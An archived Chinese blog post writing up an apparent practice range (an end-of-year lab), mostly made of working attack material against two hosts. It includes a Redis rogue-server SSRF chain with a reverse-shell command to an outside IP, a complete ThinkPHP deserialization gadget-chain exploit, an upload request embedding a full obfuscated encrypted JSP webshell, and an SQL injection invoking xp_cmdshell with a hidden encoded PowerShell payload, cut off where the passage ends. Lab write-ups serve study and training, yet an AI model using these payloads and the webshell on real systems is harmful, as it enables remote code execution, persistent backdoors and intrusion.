---
title: 打靶 - 暗月年终靶场
author: Zjacky
blog_name: Zjacky Blog
blog_url: https://zjackky.github.io/
source_url: https://zjackky.github.io/post/target-dark-moon-year-end-shooting-range-z1krwjl.html
published_at: '2024-02-01'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- Zjacky
- 打靶
summary: ‍ 前言我不是什么AY大弟子，我只是个只会自学找大佬带带的弟弟罢了，最近刚好好久没打靶了，于是看到暗月的年终靶场(结束后)迅速去打了一下，本人只拿到了两个flag，很难受，AY学生太多了各种挤来挤去难受坏了真的，不过还是可以称赞下AY的，AY的搭建靶场还是有点东西的，但建议下次可以提高审计难度和漏洞利用实际贴合性，以及...
license: 版权归原作者所有
content_hash: sha256:57d34cab44d794013c084582c7c68e0200516404d21ba44b1a843de09b4682e1
---

> **原文标题**：打靶 - 暗月年终靶场
> **作者 / 博客**：Zjacky（[Zjacky Blog](https://zjackky.github.io/)）
> **原文链接**：<https://zjackky.github.io/post/target-dark-moon-year-end-shooting-range-z1krwjl.html>
> **发布日期**：2024-02-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

‍

# 前言

我不是什么AY大弟子，我只是个只会自学找大佬带带的弟弟罢了，最近刚好好久没打靶了，于是看到暗月的年终靶场(结束后)迅速去打了一下，本人只拿到了两个flag，很难受，AY学生太多了各种挤来挤去难受坏了真的，不过还是可以称赞下AY的，AY的搭建靶场还是有点东西的，但建议下次可以提高审计难度和漏洞利用实际贴合性，以及服务器质量吧或者限时一下，几百个人日一个服务器，3389咋进啊。。。。

‍

# 打靶

‍

## 103.164.63.172

‍

### 8081

‍

扫了一下目录得到结果

```xml
[19:45:00] 200 -   39B  - /.gitignore
[19:45:06] 200 -    2KB - /.travis.yml
[19:45:29] 301 -  329B  - /application  ->  http://103.164.63.172:8081/application/
[19:45:29] 200 -  597B  - /application/
[19:45:36] 200 -   49KB - /CHANGELOG.md
[19:45:38] 200 -  693B  - /composer.json
[19:45:38] 200 -   18KB - /composer.lock
[19:46:03] 200 -    1KB - /LICENSE.txt
[19:46:23] 301 -  324B  - /public  ->  http://103.164.63.172:8081/public/
[19:46:23] 200 -  440B  - /public/
[19:46:23] 200 -    6KB - /README.md
[19:46:42] 200 -  530B  - /vendor/
[19:46:42] 200 -    0B  - /vendor/autoload.php
[19:46:42] 200 -    0B  - /vendor/composer/autoload_classmap.php
[19:46:42] 200 -    0B  - /vendor/composer/autoload_files.php
[19:46:42] 200 -    0B  - /vendor/composer/autoload_psr4.php
[19:46:42] 200 -    0B  - /vendor/composer/autoload_namespaces.php
[19:46:42] 200 -    1KB - /vendor/composer/LICENSE
[19:46:43] 200 -   16KB - /vendor/composer/installed.json
[19:46:43] 200 -    0B  - /vendor/composer/autoload_static.php
[19:46:43] 200 -    0B  - /vendor/composer/autoload_real.php
[19:46:43] 200 -    0B  - /vendor/composer/ClassLoader.php
```

发现是TP框架，并且直接访问public得到如下代码

```php
<?php
namespace app\index\controller;
use think\Cache;
use think\Controller;
class Index extends Controller
{
    public function index()
    {

        highlight_file(__FILE__);
    }

    public  function  geturl()
    {
        $url= $this->request->param('url');
        echo httpGet($url);
    }

    public function getname()
    {

      $name = $this->request->param('name');
      $article =Cache::store('redis')->get($name);
      var_dump($article);
    }

}
```

已经有感觉是SSRF打redis了，但是访问这个路由一直不成功

于是翻阅到日志

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209058.png)

​

在这个地方没有回显`Undefined index: argv`​

所以得到这个路由来访问就可以发现确实存在SSRF了

```bash
POST /public/index.php/index/index/geturl HTTP/1.1
Host: 103.164.63.172:8081
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Content-Length: 436
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36

url=file:///var/www/html/thinkphp/library/think/cache/driver/Redis.php
```

支持任何协议，但是应该是权限问题导致无法读取root权限的内容

找到redis的配置为空密码

![](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209521.png)

​

但是直接打Gopher死活打不进，最后尝试了主从复制终于进去了

```bash
python2 rogue-server.py # 开启恶意的redis主节点
python2 ssrf-redis.py # 就是主从复制的payload
dict://127.0.0.1:6379/system.exec:"whoami" # RCE
dict://127.0.0.1:6379/system.rev:107.174.228.79:7979 # 反弹shell
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209717.png)

​

但是根本写不了Webshell，因为有如下权限

![6d34383f872f4f8574de9f8baab4f4e](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209905.png)

​

后续的思路应该就是反弹过来SUID了

但是找了SUID发现没东西

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209057.png)

​

并且能写的文件都没几个，并且也不能远程下载

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209204.png)

​

于是用Bash写了下载函数下载了我的提权脚本上去测以下

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209369.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209560.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209749.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209901.png)

​

问了下原来是打redis缓存触发的反序列化，在这里能够看到他写了缓存的`get`​方法，将传入的内容从redis中获取并且进行反序列化(识别反序列化的头部并且跳过该头部进行反序列化(`think_serialize:`​))

```bash
url={{urlenc(file:///var/www/html/thinkphp/library/think/cache/driver/Redis.php)}}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209059.png)

​

那我们就可以用SSRF来写入Redis的key来通过他前面的`getname`​来触发反序列化 (参考 [https://www.moonsec.com/2221.html](https://www.anquanke.com/post/id/202966#h2-6) )

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209244.png)

​

EXP

```php
<?php
namespace think\process\pipes;
use think\model\Pivot;
class Pipes{

}

class Windows extends Pipes{
    private $files = [];

    function __construct(){
        $this->files = [new Pivot()];
    }
}

namespace think\model;#Relation
use think\db\Query;
abstract class Relation{
    protected $selfRelation;
    protected $query;
    function __construct(){
        $this->selfRelation = false;
        $this->query = new Query();#class Query
    }
}

namespace think\model\relation;#OneToOne HasOne
use think\model\Relation;
abstract class OneToOne extends Relation{
    function __construct(){
        parent::__construct();
    }

}
class HasOne extends OneToOne{
    protected $bindAttr = [];
    function __construct(){
        parent::__construct();
        $this->bindAttr = ["no","123"];
    }
}

namespace think\console;#Output
use think\session\driver\Memcached;
class Output{
    private $handle = null;
    protected $styles = [];
    function __construct(){
        $this->handle = new Memcached();//目的调用其write()
        $this->styles = ['getAttr'];
    }
}

namespace think;#Model
use think\model\relation\HasOne;
use think\console\Output;
use think\db\Query;
abstract class Model{
    protected $append = [];
    protected $error;
    public $parent;#修改处
    protected $selfRelation;
    protected $query;
    protected $aaaaa;

    function __construct(){
        $this->parent = new Output();#Output对象,目的是调用__call()
        $this->append = ['getError'];
        $this->error = new HasOne();//Relation子类,且有getBindAttr()
        $this->selfRelation = false;//isSelfRelation()
        $this->query = new Query();

    }
}

namespace think\db;#Query
use think\console\Output;
class Query{
    protected $model;
    function __construct(){
        $this->model = new Output();
    }
}

namespace think\session\driver;#Memcached
use think\cache\driver\File;
class Memcached{
    protected $handler = null;
    function __construct(){
        $this->handler = new File();//目的调用File->set()
    }
}
namespace think\cache\driver;#File
class File{
    protected $options = [];
    protected $tag;
    function __construct(){
        $this->options = [
        'expire'        => 0,
        'cache_subdir'  => false,
        'prefix'        => '',
        'path'          => './demo/',
        'data_compress' => false,
        ];
        $this->tag = true;
    }
}

namespace think\model;
use think\Model;
class Pivot extends Model{

}
use think\process\pipes\Windows;
echo base64_encode(serialize(new Windows()));
```

```bash
url=dict://127.0.0.1:6379/set:think_serialize:{{file(path)}}
```

然后再使用bitop命令Redis缓存值按位计算并获取结果保存文件名782

```bash
/public/index.php/Index/Index/geturl?url=dict://127.0.0.1:6379/bitop:not:782:think_serialize
```

然后再把保存的缓存文件加载到Redis内

```bash
/public/index.php/Index/Index/getname?name=782
```

### 8090

‍

存在开源系统

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209405.png)

​

发现给了账号密码登录有问题但是存在Cookie所以可以直接审计后台不需要审计前台了，直接搜索`upload`​就找到了

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209604.png)

​

直接传，但是传的时候会加多个目录叫`imgs/cockpit`​ 并且带着Cookie上传即可

```xml
POST /dashboard/uploadImage HTTP/1.1
Host: 103.164.63.172:8090
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Content-Length: 198
Cookie: JSESSIONID=FA8F19AB26EDEB10B32146A44AAB012F; remember-me=YWRtaW46MTcwNzM4MTYzNzcxODozNjc2ODFkMTQ0ZDY5NjcwNTRlN2NmZDhlYzQ1MTczNQ
Content-Type: multipart/form-data; boundary=------------------------wKoEIAUPcfhLzGHWDkMGqPvBlYybLlxvbAZNXtdi
Referer: http://222.194.65.173/search.php
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36

--------------------------wKoEIAUPcfhLzGHWDkMGqPvBlYybLlxvbAZNXtdi
Content-Disposition: form-data; name="file"; filename="qwe12.jsp"
Content-Type: image/jpeg

<%! String xc = "1e5334caed399aed";class X extends ClassLoader {public X(ClassLoader z) {super(z); }public Class Q(byte[] cb) {return super.defineClass(cb, 0, cb.length);}}public byte[] x(byte[] s, boolean m) {try {javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES");Class<?> aClass = Class.forName("javax.crypto.spec.SecretKeySpec");java.lang.reflect.Constructor<?>constructor = aClass.getConstructor(byte[].class, String.class);javax.crypto.spec.SecretKeySpec skeySpec = (javax.crypto.spec.SecretKeySpec) constructor.newInstance(xc.getBytes(), "AES");c.init(m ? 1 : 2, skeySpec);byte[] result = (byte[]) c.getClass()./*Zp8err57wn*/getDeclaredMethod/*Zp8err57wn*/("doFinal", new Class[]{byte[].class}).invoke(c, new Object[]{s});return result; } catch (Exception e) {return null;}} %><%  try {byte[] C36o = new byte[Integer.parseInt(request.getHeader("Content-Length"))]; java.io.InputStream inputStream = request.getInputStream(); int _num = 0; while ((_num += inputStream.read(C36o, _num, C36o.length)) < C36o.length) ; C36o = x(C36o, false); if (session.getAttribute("payload") == null) {session.setAttribute("payload", new X(Thread.currentThread()./*Zp8err57wn*/getContextClassLoader()).Q(C36o)); } else {request.setAttribute("parameters", C36o);Object f = ((Class) session.getAttribute("payload")).newInstance();java.io.ByteArrayOutputStream arrOut = new java.io.ByteArrayOutputStream();f.equals(/*Zp8err57wn*/arrOut);f.equals(/*Zp8err57wn*/pageContext);f.toString();response.getOutputStream().write(x(arrOut.toByteArray(), true)); }} catch (Exception e) {} %>
--------------------------wKoEIAUPcfhLzGHWDkMGqPvBlYybLlxvbAZNXtdi--
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209778.png)

​

拿到第一个flag

发现是docker环境(我又逃逸了好久结果没成功)

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209936.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209083.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209386.png)

​

## 103.164.63.231

‍

### 80

‍

扫了下目录

```xml
[10:49:24] 301 -  151B  - /admin  ->  http://103.164.63.231/admin/
[10:49:33] 301 -  150B  - /book  ->  http://103.164.63.231/book/
[10:49:44] 301 -  152B  - /images  ->  http://103.164.63.231/images/
[10:49:45] 301 -  153B  - /Install  ->  http://103.164.63.231/Install/
[10:49:47] 200 -    6KB - /login.aspx
[10:49:48] 301 -  147B  - /m  ->  http://103.164.63.231/m/
[10:49:57] 200 -   13KB - /register.aspx
[10:49:57] 301 -  152B  - /report  ->  http://103.164.63.231/report/
[10:50:03] 301 -  151B  - /style  ->  http://103.164.63.231/style/
[10:50:04] 301 -  150B  - /temp  ->  http://103.164.63.231/temp/
[10:50:04] 301 -  154B  - /template  ->  http://103.164.63.231/template/
[10:50:06] 403 -    3KB - /Trace.axd
[10:50:06] 301 -  153B  - /uploads  ->  http://103.164.63.231/uploads/
```

可以注册，但是发现存在可疑的`report`​,点了几个功能点

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209562.png)

​

发现bp开到了sql的点

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209724.png)

​

注入点 `ctl00hf_roomids`​ 于是直接进行注入

当然先前也是给了源码的，这里其实有两个点

#### SQL

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209007.png)

​

最直接的加载页面后自动调用了`this.BuildSQL();`​方法，然后获取`hf_roomids`​参数直接进行拼接执行

```c#
this.hf_roomids.Value = Helper.FormatIds(this.hf_roomids.Value);
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209403.png)

​

最后EXP

```xml
POST /report/DataAnalyze.aspx HTTP/1.1
Host: 103.164.63.231
Content-Length: 1469
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://103.164.63.231
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.5790.171 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://103.164.63.231/report/DataAnalyze.aspx
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close

__EVENTTARGET=ctl00$cont_form$ddl_month&__EVENTARGUMENT=&__LASTFOCUS=&__VIEWSTATE=/wEPDwUKMTM3Njc5NjU0OA9kFgJmD2QWAgIHD2QWAgIBD2QWCgIBDxBkDxYIZgIBAgICAwIEAgUCBgIHFggQBQQyMDE5BQQyMDE5ZxAFBDIwMjAFBDIwMjBnEAUEMjAyMQUEMjAyMWcQBQQyMDIyBQQyMDIyZxAFBDIwMjMFBDIwMjNnEAUEMjAyNAUEMjAyNGcQBQQyMDI1BQQyMDI1ZxAFBDIwMjYFBDIwMjZnFgECBWQCAw8QZA8WDGYCAQICAgMCBAIFAgYCBwIIAgkCCgILFgwQBQExBQExZxAFATIFATJnEAUBMwUBM2cQBQE0BQE0ZxAFATUFATVnEAUBNgUBNmcQBQE3BQE3ZxAFATgFAThnEAUBOQUBOWcQBQIxMAUCMTBnEAUCMTEFAjExZxAFAjEyBQIxMmcWAWZkAhUPFgIeC18hSXRlbUNvdW50AgUWCgIBD2QWAmYPFQQIQkogUm9vbTECMjABMQExZAICD2QWAmYPFQQIQkogUm9vbTICMTABMgEyZAIDD2QWAmYPFQQIQkogUm9vbTMCNTABMwEzZAIED2QWAmYPFQQIU0ggUm9vbTECMTABNAE0ZAIFD2QWAmYPFQQIU0ggUm9vbTICMjABNQE1ZAIXDxYCHwACAxYGAgEPZBYCZg8VAwnlhavniKrpsbwBMABkAgIPZBYCZg8VAwblkpbllaEBMABkAgMPZBYCZg8VAwbpspzoirEBMABkAhkPFgIfAAICFgQCAQ9kFgJmDxUDDOWGhemDqOS8muiurgEwAGQCAg9kFgJmDxUDDOWklumDqOS8muiurgEwAGRkA3L1ts3K/VQiXHAwGrArU2npVvTb2dKu/BkIiIfXiXk=&ctl00$cont_form$ddl_year=2024&ctl00$cont_form$ddl_month=3&ctl00$cont_form$hf_hours=,,,,,&ctl00$cont_form$hf_it=八爪鱼,咖啡,鲜花&ctl00$cont_form$hf_admin=内部会议,外部会议&ctl00$cont_form$hf_other1_count=&ctl00$cont_form$hf_other1_num=&ctl00$cont_form$hf_other2_count=&ctl00$cont_form$hf_other2_num=&ctl00$cont_form$hf_roomids=1,2,3,4,5;exec%20master..xp_cmdshell 'powershell.exe -nop -w hidden -encodedcommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgALABbAEMAbwBuAHYAZQByAHQAXQA6ADoARgByAG8AbQBCAGEAcwBlADYANABTAHQAcgBpAG4AZwAoACIASAA0AHMASQBBAEEAQQBBAEEAQQBBAEEAQQBLADEAVwBhAFcALwBpAFMAaABiADkAbgBQAHcASwBmADIAZwBKAFUARQBqAEMAVABuAGkAagBsAHAANwBCAE4AaABqAGIATABEAFoATABUAEYANABVAGwAYwBzAEYARgBKAFMAMwA4AGcATABtAFQAZgAvADMASwBSAHQASQBwADYAZgBUAE0AeQAzAE4ASQBDAEYAWAAyAFgAYwA1AGQAZQA1AFMAMQAwAEQAUgB2AFIARgBSAEQAQwBQAE4AcwB4AEYAMwB2ADAAQQAwAHgASgA3AEwAMQBXADUAdgAxADcARQBMAG8AMgB5AGQATABkADQAMgBLAEgAcgB6AHEAUQBmAGYAZwBHADEAVABGAEkAYgBjADMANwBjADMARQAwAEMAQgB3AHgAVwAvAEoASQBDACsATwBaADQAZABFADEAVABtADgAawAwAG0AaQBPAHkAWQBvAHQATABOAHoAZQAxAE4ALwBpAHAAMgBRADcAQgBHAGIAeQA2AEkAYwBJAEwAZQBIAEIAUgB0AFAAVAB2AGsAdgBuAEwARgBGADkANwAzAEIAYwA4AEIAMgBIADMAOQA0ADQAOQBlAFQAQwBsAHkAbwAvAFAAKwBvAFkAOABpAFAAZwB5AFIAWQB4AEcATQB3AG0ASwBKACsAeQBlADMAMwBDAEsASwA3AHMAZgBXAEQAcwBHAEkAKwA1AHYANwA4AHYAYgBRAEoANQA0AEYAeQBFAFUAcwA3AFEARwA0AFoAYQBmAGcAWABUAHYANwBwAG4AbwBRAFoAQwBkADQATQBIAHkAQwBvADIATABoAHIANwA4AEsAcABaAGYANwA2AHUAdQBEAEcATQBTAEEAaABNAFcAQwBrAFkAWQBSAGMAaAA1AHMAUQBnAG8AbAA3AGwAcwBwAGMAegBoAEwAZgBWAFEAcwBhAEIAaABTAEwALwBUAFcAMABjAE0AUwB1AC8AWABhAHcAegB4AEgAUAA4AHIAQgBhADIAZgBzAGgAZABMAGwAWgBCAHMAZgBzAEgAUAA4ACsAcABDAFoAMQBiAE4ATwBzAGMAQwBXAEUAOABZAE4AZgArAGEAdwBVAE8AWgBlAE0AbgA4AHYAcgA2AC8AYwBuACsAOQBvADkATgBpAE4AcwBJAE0AZQBaAEQAZABDADEAUABNAE4AUgBCAE0ATQBVAGYAZwB3AEEASwA1AE4AawBJADcAVwBUAEsAMABRAHMAcABpADUAbQAwAEsASgBnAGEAQQBvAGkAcQBuAEwAWABiAEUAdwB2AGMAVABiAG8AKwBJAFgATgB5AGEAawB6AE8AeQArAC8ASwA3AGQAMQArAEkASQBIAGEANwBrAC8AcQA1AFMAOABhAE0AUwBrADUAcABFAHQARgBTACsANQBNAFQAdgAwAEsASABsAGUAWABNADIAeAA0ADcAegBFAC8AbwBQAHkAVgBWAGkAdgA1ADgAUwByAEgAVAA3ADcAYgBOAFUAdABSAEYAQgBHAHgAQwBoAHQANABqAHgAKwB5AEYAWABiADIAOQB1AFgAdgBJAGwAWQB1AGMAcABUAHIAdwBRADUAMwBwAGYAdQBVAHEAWgAwAHgAZwBJAEUASABrADAAegBjAEkANQBvAHoARQBxAHYAWAA2AFAAegA5AG4AdABWAFQATQBzAC8AOQBKAFEAOQBhAHAAMQAwAFQAbQBIADUANAB6AGoASwAvAGUAeQA4AEwARAA5AGUAbgB0AFQAdQByADEAawBUAC8AYgArAHoAWQBvAHgAcwBSAEgATgB2AHYAKwA2AEcAZwBTADAAeABpADQAUwBVAGgAYwA0AEcARgA0AFQAdgB2AGgAWgB6AE4AQwBhAG8ASgB5AFAAaAA2AHYAWQBpAE8ARQBzAEYAaQA0AGYAawBDADEAYwAyAEMAbABrAGgATAA3ADgAcgBDAFkANgBPAEgAcgBYADcAWgA3AEIAOABaAEQARgBQAFcAUwBvAFcARQBxAFUAZgBnAFIAegBqAG0ARwB4AEkATABzAGEAYwBoAGgALwA1AHoAMQBMADAAeQA5AHIAVgBtAGIAbwBLAG4AMABwAHIAZgBUAHEAUABkAHQAbgB1AGQAdwBqAEkAQQB6AEwAMwBDAFIAbQBkAFEANwBMAG4ASQBFAEEAUQBYAGEAWgA0ADkAMABRAFgAegA3AHgAYwBlAFQAbAB5ADgASgAzAHUARgBwAE0ASQBnAHgAQgBHAEYAMwBOAHYAWgBZACsAbwBmAFQAaQB1AHUAZQA1AHIARwBKAGkAeQBLAEwATABhAEoAZwBaAFAAbwBJAFkAawBJAHkAVgBNAGoAZgBBAE4AdQBxAG0AQgB0ADUAYwBJAFIAUQArADUAYQBRAEgAQwBHAEUAbAB4AHkAdwBsAEwAQwBiAHMAVABjAGEARgBFAFcAVQA1AFEAKwAzAHkAdgArAGQASAA2AGMARgBBAGsAZQB6ADQAQgBEAGwATQBPAHUAOQBDAEUAZwBFAGIAMQBuAE0AdQBGAFoAVwBuAEcAOQBnAGcAdQAvAEEAZgBZAEYALwByADUARgB3AFUARwBWAGQAWABrAGoANgBBAFoAZwBsAGcARQBDADgAcQBjAHcAdABNAEkAOQBiAFgAQwB1AFcAZgBFAHUAOQAvAGcALwBkAGoAaQAvAGsAQgBaAG8AKwBpAFMAeQBDAEwAZQBTAEgASwBhADkAYgBRAHoAMQAyAEEAcwBSAFAAaQBFADIAdgBHAEsATwBDAGUAUwBsAGsASgB2AG4AVABUAEsASwB1AGwAMwBBAHoATQByAHAAdQB2ADcAMABUAG4AdABOAEsASQBLAFUAbgBVAGMANwBvAGcAUgBLADIARwBrAGYAZQA0AFkAcQBGAGUAaQB6AGYASAB6AGsAUgB0AHAAZABwAE8AcgBnADEAVAAwAHgAMABkAG8AYgB1AGcAWQBpAEwAMQBRAFcAdAA3AG4ATgBaAGkARAA4ADQAaQBHAGcAeABFAGcAZQAxADEAVwBBAHQARAAwAGkAZQArAHQAVgBVAEQAYwBGAFIAMwB1ADIATwBuADkANQB5AEsARQA3ADYAbQA0AGgAWgB1AFkAagBsAFcAdQB5AGQAWAB3AHQAQgBoAGUAdABPAHgAWgArAG8AZABLAGkAYwBqAHkAUwBOAGgAVwArAGwASgB5AHoAbgBBAHUAeQBEADMARgBUAHUATgBxAGkAMgBDAFYARAAzAEIAMQBwAGEATwBhADgAZwB6AEQANgBOAEEAVABpAGEAOAB2AFUAeABnAHkAMQBFADgAcQBSAFUAeAAzAFUAVQBzAHgAagA0AFYANAAvAEgARQBqAE4AVgBBAGQAVwBUAGMAMgBDAGIAQwBJAGgAbwBtAGMAdgA5AHAAbwBOAFIATQA4AEUAUwBzAE4AcwByADEANwBTAEQAegBaAFEAYQBiAEIARwBUADcAVQB5AGYAYgA0ADYAQwBIAGEATwBiAEgAWgBPAHkAagBlAHIAVwBGAGwAcwBPADIANgBmAG8AWQBMAGUAUABOADYAVABEAEMAMABEADQASgBxAEQAWgBrADcAMgBOAFAAZwAzADUAWQBIADUAMwBnAGUAcgAvAGYAQQBiADgANgBOAC8AWgBWAFoAVABaAGYAUABUAE4AdQBxAGkAQwBnAGsAdABXAGkAaAB1AG0AVABaAE0ASABQADkALwBYAEoAaQB1AGIAWQBFAG8AbABoAEgARwBVADQATQBhAHcATgBUADYAYQAvAFgAOQBtAEwAUQBLAHgAUABMAEgAawArAEkARABTAEkAaAA5AGkAcABQADYAVgB5AGUAcABGAHgAaABxAGwAaABkAE4AbABUAFcAZABsAEsAOABOAFMAMABUADcAVgAwADQARABkAEEAaQAyAEwARwA2AFoASAA1AGEAVwBmADgAdwBuAG0ANABrADUAZABqAEYAegA1AEwAMgBJAEgAYgBtAHEARAB2AFkATQBlAEoAZwB5AGIARAAzAFIAaQBNAGgAcwByAHoAawBRAGIAUgBrAEEAWQBKAEMAWgByAGoAQwBjAHgAdwA1ADMAcQBaAC8ATABSAEIAeABsAFUAbQBIADEAZwA3AFYAUQBGADMATQB0AFoAMgBvAEgATQBLAFYAUQBVAGwAMgBUAHEAZABDAE0AbwB4AGwAWABmAHkAVQA5AHoATgA5AEkAUQBCADYAVgBvAEQAYwBkAGUASgBnAHMANQA2AE8AQgB2ADQAcgBVAGgANABWAEcAZAByADYAUgBrACsARwBpADMAcwBVAHYAWAB4AGUAZQA5ADEATgBHAEUANQBvAGMASABPAGgASQB5AFcAeABxAG4AaQBpADAARwByAE8AMgAzAEgAYwBBAHYAOQB1AGMATwBMAGkAMQBTAE0ARwBzAE8AdABhAHAAawBoAFQAbgB1AG0AegBJAHMAcgBZAGQAcQBFAEMAcABEADEAdQB0AHYAVABGADEAdgArAGEASQB4AHEAYwAzAEcAbABDADgANQBRADEAUABmAFYANQAvADUAMABGAE0AOABrAG8AcwB3AHEAbgBaADcAUQBOAFUAZgBpAFEAVgBPAG4ANABuAEUAOAByAHcAeQBmAGoAYgAwADAAMABiAGMAYgB3AFgASwA3AHcAVwBxAGoAQQBVAEgAWABUAEwANgB1AHMAMwBqAFkAMgBrAEwAaQBCAGUAcwBaAEMAdABLADAAWQB2AFQANQBVAGMAVQBhAFQAQgBmAFMAYwBTAFAAWQBWAFUAbgBSAEsANgB2AFIANABuAEIAWQBNAG4AbABGAHgAZgB1AGQAdgBuAEEAVwBkADIAWgBMAEkAZQA1AEEARAAzAFEAbAA4AFEAWQB5AG0ASwB5AFYAawB6AHMAMABOAHkAWQBaAG4AcwBJACsAdABQAHgAQgAyAGoAcgBCAHgAWAA3AFgAVQAxAGQAYgArAEQAaQB6AHgAagBXAHgAQwBWAHAAcAA1ADMARwBrAGoALwAwAG0ARQBqAGQAVgBDAEIAdABVAFcAegBhAFcAcABvAHAAaABlADQAaQBzAGMARwBKAEwASgBIAEIAUABlADMAYwBjAGEAWgB2AHUAZABGADMAWgBnACsAQQB3ADAAVAAwAGMAYQBnAFoAVwBzAEUAVQBxAHgAOABlAE8AYgBTADYAVAB1ACsARgAyAGcAMwBpACsAbwA5AGIANQBxAGEAMAAwAEQAbgBLAEgAcwBIAG8ASgB3AFEAUQA5AGkAagBGAE4AUgBxADYAegByADYAMwBiAG0AagArAHQAegBBADgATgBaAGEAYQBkAEQAagBYAGsAZABCACsAZgBsAHMAcwA0AFgAcABFAEcAUABTAHoAYwAzAG4AUwB3ADMAeABoAEMAcQA0AGsAOQB6ADAAbgBzAGQAVwB3ADkAagBzAGEAKwAyAEQAZgBYADQAQgBBADQAUwBJAGkAYQBLAHcAagBCAFcAaQBYAGQAZABuAFcAcQBqADMAdQBMADUAbAAyAFUAYQBGADcAMwBlAGQAQgBhAEcARQA5ADkASAB2AEIAdQBMADQAUwAxAGIAVQBlAHMAZABDAGQAagBYADcAZwBiAEQAagBxAFYASgBUACsAUgBWAC8ASgBJAFUANQA1ADIAcABsACsAZgBFAFUAKwBxAG4AbgBNADYAVwBMAEYAYwBaAFQAVwBxAFcAUABJAHAAcQAxAFUARgBtAEgAbgBOAEsAaQB2AFUAcwBBAC8ASAA2AEYAUQBEADcAZQA0AEIAOQB1AFAAZwB5AFAANABWAGwAcABOADMAUwB5AFoANwB5AEcAUwBDAG8ATQBiAHkAVwByAE8AVwB3AFkASABsAE4AVwBnAEoATAB0ACsAeQBkAG8AdgBtAFEAZwBwADYATwBwAFgAagBIAHEAdAA3AHEANABMAHEAVQBSAHUAawA1AGsANQBtAGQAdQBHAGQAbwBDAGEAagBOAHEAeAAzADUAWgBuAEUAVgB3AHkAcABDADAAZQBpAEwAbABxAEMAUABnAFgAeQBTAFQALwBwADQAZgA1AHIAMwBpAHIAWABIAG0AWABUAHoAegBHAGIASwBQADcAQgBzAGUAYwA5AGkAYgBqADMAaABzAGYAYQBIAEcAdQB2ADIAZgB1ADcAdQA3AHcAbAAzAHIAeAAvAGUAdgBsAHkAZgBMADIATwBrAGUALwA3AGUAKwB2AEkAegBOAFcAYgB0AHoAZgBmAHIAdgBOAEMAQQBqADUAMAB6AFYAOQBOAFoAeABxAGcANABSAFkAUQAxAGsAMwBaAGgASABXADkASAB5AFcAUABTAHAAYwA1AGEAZQBMAGgAVABLAE4AWQAvAEgAeQAwADMAeQBQAHEASQBzAEwARwBYAGoAWQBZAFgAMgA4AFYAbgBoAEEAUABaAHAAUABkAEwAMABhAHMAUAA5AC8ANwBQAHIAcwA5ADUAMgB4AFoAcgAzADIANgBLAG4AMgAvAEkARQBxAGwANgA5AFYAbgB4AGUAdAAxAFAAdgA1AGMAagBuAGkAZABBAHIAOQBmAEoAUwB0ADIAdgB2AEkASABJAGwAWABrAGIAcQBKAHQAbQBhAHMAYwA2ADUAVgBLAEoAWABzADIASwBzAHoAYQA3AHgAUABUADgALwB5ADAAKwBHADYAdgBuAE0AMQAvAEgANgBCADgAZABFAFYAeQBWACsAOABEAEcANAAxAGQAQgAvADAAZgBZAC8AQwBEADEALwAvAE8AYgBzAFoAZgBQAGsATgArAFoAeQA5AEgAOQBEAGwAbAAyAGEAWAA4AEwAOQAvAGcAbgBiAEwAagBEA